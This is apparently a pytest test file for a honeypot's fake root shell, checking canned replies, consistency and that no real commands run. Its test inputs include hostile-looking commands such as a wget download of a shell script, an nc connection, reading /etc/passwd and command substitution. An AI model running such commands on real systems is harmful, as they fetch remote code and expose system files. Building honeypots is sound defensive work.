import random

import pytest

from honeytrap.shell import LONGEST_REPLY, PASSWORD, PROMPT, REPLIES, USERNAME, WELCOME, reply_to


@pytest.mark.parametrize(
    ("command", "answer"),
    [
        ("whoami", "root\n"),
        ("  uname   -m ", "x86_64\n"),
        ("uname -m\r", "x86_64\n"),
        ("cd /tmp; nproc; rm -rf x", "2\n"),
        ("whoami && nproc", "root\n2\n"),
        ("whoami;nproc", "root\n2\n"),
        ("whoami\nnproc\n", "root\n2\n"),
        ("cat /proc/cpuinfo | grep name | wc -l", "2\n"),
        ("", ""),
        (";;&&;", ""),
        ("wget http://192.0.2.9/x.sh", ""),
        ("WHOAMI", ""),  # Linux makes a difference too
        ("whoami x", ""),
        ("/bin/whoami", ""),
        ("echo whoami", ""),
    ],
)
def test_replies(command, answer):
    assert reply_to(command) == answer


@pytest.mark.parametrize(
    "command",
    [
        "echo zq9marker",
        "zq9marker",
        "whoami; zq9marker",
        "$(id)zq9marker",
        "`whoami` zq9marker",
        "cat /etc/passwd zq9marker",
        "printf '\\x1b[2J'zq9marker",
        "{0} {REPLIES} %s zq9marker",
    ],
)
def test_no_text_of_the_client_comes_back(command):
    assert "zq9marker" not in reply_to(command)


def test_whatever_comes_only_known_lines_go_out():
    dice = random.Random(7)  # noqa: S311 - always the same tests, not a secret
    pieces = [*REPLIES, ";", "&&", "|", "\n", " ", "$", "`", "\x00", "\x1b", "é", "../", "'", '"']
    known = {line for text in REPLIES.values() for line in text.splitlines()}
    for _ in range(2000):
        command = "".join(dice.choice(pieces) for _ in range(dice.randrange(12)))
        assert set(reply_to(command).splitlines()) <= known


def test_a_command_starts_nothing_and_opens_nothing(monkeypatch):
    def forbidden(*_, **__):
        raise AssertionError("the false shell did something real")

    for name in ("os.system", "os.popen", "subprocess.Popen", "builtins.open", "socket.socket"):
        monkeypatch.setattr(name, forbidden)
    assert reply_to("cat /etc/passwd; whoami; touch /tmp/x; nc 192.0.2.9 80").endswith("root\n")


def test_a_short_command_cannot_ask_for_a_long_answer():
    assert len(reply_to("cat /etc/passwd;" * 5000)) == LONGEST_REPLY


def test_the_passwd_file_has_no_real_user():
    # The real /etc/passwd of this computer would say something about its owner.
    names = [line.partition(":")[0] for line in REPLIES["cat /etc/passwd"].splitlines()]
    assert names == ["root", "daemon", "www-data", "sshd"]


def test_all_answers_are_about_the_same_computer():
    # Two answers that do not fit together would tell an attacker that this is a trap.
    name, kernel, machine = (reply_to(c).strip() for c in ("hostname", "uname -r", "uname -m"))
    everything = reply_to("uname -a")
    assert everything.startswith(f"Linux {name} {kernel} #")
    assert (
        everything == reply_to("uname -s -v -n -r -m").strip() + f" {machine} {machine} GNU/Linux\n"
    )
    assert f"{USERNAME}@{name}:~# " == PROMPT
    assert f"(GNU/Linux {kernel} {machine})" in WELCOME
    system = reply_to("cat /etc/issue").removesuffix(" \\n \\l\n\n")
    assert WELCOME.startswith(f"Welcome to {system} (")
    assert reply_to("id").startswith(f"uid=0({USERNAME})")
    assert reply_to("pwd").strip() == f"/{USERNAME}"


def test_the_login_is_one_that_attackers_know():
    # Not a password that somebody could use for something real.
    assert (USERNAME, PASSWORD) == ("root", "123456")
